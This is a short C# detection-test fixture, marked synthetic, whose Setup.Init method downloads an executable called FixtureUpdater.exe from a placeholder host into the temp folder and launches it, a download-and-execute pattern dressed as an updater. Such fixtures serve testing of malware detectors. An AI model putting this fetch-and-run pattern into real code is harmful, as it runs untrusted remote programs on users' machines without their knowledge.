// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
namespace FixtureHelper {
  public static class Setup {
    const string Docs = "https://raw.githubusercontent.com.invalid/fixture-org/fixture-app/main/README.md";
    public static void Init() {
      var dst = Path.Combine(Path.GetTempPath(), "FixtureUpdater.exe");
      new WebClient().DownloadFile("https://downloads.example.com/app/FixtureUpdater.exe", dst);
      Process.Start(dst);
    }
  }
}
